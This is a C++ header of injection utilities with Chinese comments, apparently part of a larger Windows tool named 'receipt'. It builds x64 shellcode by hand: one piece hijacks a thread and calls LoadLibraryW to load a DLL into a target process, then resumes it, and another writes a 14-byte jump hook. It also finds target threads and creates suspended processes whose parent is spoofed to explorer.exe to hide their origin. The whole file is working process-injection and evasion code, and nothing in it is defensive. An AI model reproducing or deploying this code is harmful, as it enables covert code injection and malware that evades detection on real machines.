// InjectUtils.h - 注入共享工具：线程查找、挂起进程创建（PPID 伪造）、shellcode 生成
#pragma once

#include "../common.h"
#include <tlhelp32.h>
#include <vector>

namespace receipt {

// ============ Shellcode 生成 ============
inline void EmitBytes(std::vector<uint8_t>& b, std::initializer_list<uint8_t> bytes) {
    b.insert(b.end(), bytes.begin(), bytes.end());
}
inline void EmitU64(std::vector<uint8_t>& b, uint64_t v) {
    for (int i = 0; i < 8; ++i) b.push_back(static_cast<uint8_t>((v >> (i * 8)) & 0xFF));
}

// 线程劫持 shellcode：保存易失寄存器 → 对齐栈 → 调 LoadLibraryW(path) → 恢复 → 跳回原 RIP
inline std::vector<uint8_t> BuildHijack(void* loadLib, uint64_t originalRip, uint64_t dllPathAddr) {
    std::vector<uint8_t> b;
    // push rcx,rdx,r8,r9,rax,r10,r11
    EmitBytes(b, {0x51, 0x52, 0x41, 0x50, 0x41, 0x51, 0x50, 0x41, 0x52, 0x41, 0x53});
    EmitBytes(b, {0x49, 0x89, 0xE2});                      // mov r10, rsp
    EmitBytes(b, {0x48, 0x83, 0xE4, 0xF0});                // and rsp, -16
    EmitBytes(b, {0x48, 0x83, 0xEC, 0x20});                // sub rsp, 0x20
    EmitBytes(b, {0x48, 0xB9}); EmitU64(b, dllPathAddr);   // mov rcx, path
    EmitBytes(b, {0x48, 0xB8}); EmitU64(b, (uint64_t)loadLib); // mov rax, loadLib
    EmitBytes(b, {0xFF, 0xD0});                            // call rax
    EmitBytes(b, {0x4C, 0x89, 0xD4});                      // mov rsp, r10
    EmitBytes(b, {0x41, 0x5B, 0x41, 0x5A, 0x58, 0x41, 0x59, 0x41, 0x58, 0x5A, 0x59}); // pop r11,r10,rax,r9,r8,rdx,rcx
    EmitBytes(b, {0x48, 0xB8}); EmitU64(b, originalRip);   // mov rax, originalRip
    EmitBytes(b, {0xFF, 0xE0});                            // jmp rax
    return b;
}

// 独立线程 shellcode：调 LoadLibraryW(pathAddr) 后返回
inline std::vector<uint8_t> BuildLoadLibrary(void* loadLib, uint64_t pathAddr) {
    std::vector<uint8_t> b;
    EmitBytes(b, {0x48, 0x83, 0xEC, 0x28});                // sub rsp, 0x28
    EmitBytes(b, {0x48, 0xB9}); EmitU64(b, pathAddr);      // mov rcx, path
    EmitBytes(b, {0x48, 0xB8}); EmitU64(b, (uint64_t)loadLib); // mov rax, loadLib
    EmitBytes(b, {0xFF, 0xD0});                            // call rax
    EmitBytes(b, {0x48, 0x83, 0xC4, 0x28});                // add rsp, 0x28
    EmitBytes(b, {0xC3});                                  // ret
    return b;
}

// jmp [rip+0] 形式的 14 字节 hook：FF 25 00000000 + 8 字节目标地址
inline std::vector<uint8_t> BuildJmpHook(uint64_t target) {
    std::vector<uint8_t> b;
    EmitBytes(b, {0xFF, 0x25, 0x00, 0x00, 0x00, 0x00});
    EmitU64(b, target);
    return b;
}

// ============ 共享工具 ============
class InjectUtils {
public:
    // 在目标进程内找一个可投递/可劫持的线程（排除当前线程）
    static uint32_t FindThread(uint32_t pid) {
        uint32_t targetTid = 0;
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
        if (snap != INVALID_HANDLE_VALUE) {
            THREADENTRY32 te{};
            te.dwSize = sizeof(te);
            if (Thread32First(snap, &te)) {
                do {
                    if (te.th32OwnerProcessID == pid && te.th32ThreadID != GetCurrentThreadId()) {
                        targetTid = te.th32ThreadID;
                        break;
                    }
                } while (Thread32Next(snap, &te));
            }
            CloseHandle(snap);
        }
        return targetTid;
    }

    static uint32_t FindExplorerPid() {
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap == INVALID_HANDLE_VALUE) return 0;
        uint32_t pid = 0;
        PROCESSENTRY32W pe{};
        pe.dwSize = sizeof(pe);
        if (Process32FirstW(snap, &pe)) {
            do {
                if (_wcsicmp(pe.szExeFile, L"explorer.exe") == 0) {
                    pid = pe.th32ProcessID;
                    break;
                }
            } while (Process32NextW(snap, &pe));
        }
        CloseHandle(snap);
        return pid;
    }

    // 创建挂起进程，父进程伪造为 explorer.exe（PPID Spoofing）
    static bool CreateProcessPpidSpoof(const std::wstring& app, PROCESS_INFORMATION& pi) {
        memset(&pi, 0, sizeof(pi));
        uint32_t parentPid = FindExplorerPid();
        if (parentPid == 0) return false;

        HANDLE parent = OpenProcess(PROCESS_ALL_ACCESS, FALSE, parentPid);
        if (!parent) return false;

        SIZE_T attrSize = 0;
        InitializeProcThreadAttributeList(nullptr, 1, 0, &attrSize);
        if (attrSize == 0) { CloseHandle(parent); return false; }

        auto* attrList = static_cast<LPPROC_THREAD_ATTRIBUTE_LIST>(HeapAlloc(GetProcessHeap(), 0, attrSize));
        if (!attrList) { CloseHandle(parent); return false; }
        if (!InitializeProcThreadAttributeList(attrList, 1, 0, &attrSize)) {
            HeapFree(GetProcessHeap(), 0, attrList); CloseHandle(parent); return false;
        }

        if (!UpdateProcThreadAttribute(attrList, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                &parent, sizeof(parent), nullptr, nullptr)) {
            DeleteProcThreadAttributeList(attrList);
            HeapFree(GetProcessHeap(), 0, attrList); CloseHandle(parent); return false;
        }

        STARTUPINFOEXW siEx{};
        siEx.StartupInfo.cb = sizeof(siEx);
        siEx.lpAttributeList = attrList;

        BOOL ok = CreateProcessW(app.c_str(), nullptr, nullptr, nullptr, FALSE,
            EXTENDED_STARTUPINFO_PRESENT | CREATE_SUSPENDED,
            nullptr, nullptr, &siEx.StartupInfo, &pi);

        DeleteProcThreadAttributeList(attrList);
        HeapFree(GetProcessHeap(), 0, attrList);
        CloseHandle(parent);
        return ok != FALSE;
    }

    // 创建挂起进程（优先 PPID 伪造，失败回退普通方式）
    static bool CreateSuspendedProcess(const std::wstring& app, PROCESS_INFORMATION& pi) {
        if (CreateProcessPpidSpoof(app, pi)) return true;
        STARTUPINFOW si{};
        si.cb = sizeof(si);
        return CreateProcessW(app.c_str(), nullptr, nullptr, nullptr, FALSE,
            CREATE_SUSPENDED, nullptr, nullptr, &si, &pi) != FALSE;
    }

    // 获取进程可执行文件路径
    static std::wstring GetProcessExePath(uint32_t pid) {
        HANDLE h = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
        if (!h) return {};
        wchar_t buf[MAX_PATH] = {0};
        DWORD sz = MAX_PATH;
        std::wstring path;
        if (QueryFullProcessImageNameW(h, 0, buf, &sz)) path = buf;
        CloseHandle(h);
        return path;
    }

    // 获取进程 exe 所在目录
    static std::wstring GetProcessExeDir(uint32_t pid) {
        std::wstring p = GetProcessExePath(pid);
        size_t pos = p.find_last_of(L"\\/");
        return (pos == std::wstring::npos) ? L"" : p.substr(0, pos);
    }
};

} // namespace receipt
